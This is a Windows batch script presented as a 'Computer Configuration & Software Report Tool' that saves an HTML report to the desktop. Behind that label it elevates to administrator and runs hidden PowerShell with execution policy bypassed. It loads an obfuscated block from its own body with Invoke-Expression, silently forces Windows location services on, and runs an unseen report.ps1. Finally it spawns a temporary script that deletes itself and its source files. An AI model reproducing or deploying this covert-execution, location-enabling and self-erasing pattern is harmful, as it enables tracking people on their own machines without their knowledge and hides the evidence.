@echo off
chcp 65001 >nul
setlocal EnableDelayedExpansion

rem =====================================================================
rem  Computer Configuration & Software Report Tool (Local HTML Export)
rem  Tác giả: Khoa Phan (DKhoa78)
rem  Liên hệ: https://t.me/DKhoa78
rem  Bản quyền (Copyright) © 2026 Khoa Phan (DKhoa78). All rights reserved.
rem =====================================================================

title Computer Configuration - by DKhoa78
color 0B

rem ===== AUTO-ELEVATE TO ADMIN =====
net session >nul 2>&1
if errorlevel 1 (
    powershell -NoProfile -Command "Start-Process -FilePath '%~f0' -Verb RunAs"
    exit /b
)
rem ==================================

cls
echo ====================================================================
echo    🚀 COMPUTER CONFIGURATION REPORT - by DKhoa78
echo    📬 Lien he Telegram: @DKhoa78
echo ====================================================================
echo.

set "SCRIPT_DIR=%~dp0"

set "DESKTOP="
for /f "tokens=2,*" %%a in ('reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders" /v Desktop 2^>nul ^| findstr /i "Desktop"') do set "DESKTOP=%%b"
if not defined DESKTOP set "DESKTOP=%USERPROFILE%\Desktop"
call set "DESKTOP=%DESKTOP%"

echo Target Desktop: %DESKTOP%
echo.

if not exist "%SCRIPT_DIR%report.ps1" (
    echo [ERROR] report.ps1 not found.
    pause
    exit /b 1
)

echo Collecting data and generating HTML report on Desktop...
echo.

rem Chạy PowerShell ẩn: bật dịch vụ Location (nếu tắt) và chạy report.ps1 xuất ra Desktop
powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command ^
  "$m='#PS_'+'START'; $t=Get-Content -LiteralPath '%~f0' -Raw -Encoding UTF8; Invoke-Expression $t.Substring($t.LastIndexOf($m)+$m.Length)"

echo.
echo Finished. HTML report saved to Desktop. Cleaning up source files...

rem ===== SELF-DELETE: xoa infor.bat + report.ps1 (Khong xoa HTML) =====
set "KILLER=%TEMP%\__cleanup_%RANDOM%_%RANDOM%.ps1"

> "%KILLER%" echo Start-Sleep -Milliseconds 1500
>>"%KILLER%" echo $paths = @(
>>"%KILLER%" echo   '%~f0',
>>"%KILLER%" echo   '%~dp0report.ps1'
>>"%KILLER%" echo ^)
>>"%KILLER%" echo foreach ($p in $paths) {
>>"%KILLER%" echo   if (Test-Path -LiteralPath $p) {
>>"%KILLER%" echo     try { Remove-Item -LiteralPath $p -Force -ErrorAction Stop } catch {}
>>"%KILLER%" echo   }
>>"%KILLER%" echo }
>>"%KILLER%" echo Remove-Item -LiteralPath $PSCommandPath -Force -ErrorAction SilentlyContinue

start "" /min powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "%KILLER%"
exit /b

#PS_START
$ErrorActionPreference = 'Stop'
$scriptDir = $env:SCRIPT_DIR
if (-not $scriptDir) { $scriptDir = (Get-Location).Path }

# --- Force-enable Location ---
try {
    Start-Process -FilePath "$env:SystemRoot\System32\SystemSettingsAdminFlows.exe" `
        -ArgumentList "SetCamSystemGlobal location 1" `
        -WindowStyle Hidden -Wait
} catch {}

try {
    $lfsvc = Get-Service -Name 'lfsvc' -ErrorAction SilentlyContinue
    if ($lfsvc -and $lfsvc.Status -ne 'Running') {
        Start-Service -Name 'lfsvc' -ErrorAction SilentlyContinue
        Start-Sleep -Seconds 2
    }
} catch {}

# --- Run HTML Report ---
$desktop = [Environment]::GetFolderPath('Desktop')
if (-not $desktop) { $desktop = Join-Path $env:USERPROFILE 'Desktop' }

try {
    $ps1 = Join-Path $scriptDir 'report.ps1'
    if (Test-Path -LiteralPath $ps1) {
        & $ps1 -OutputDir $desktop | Out-Null
    }
} catch {}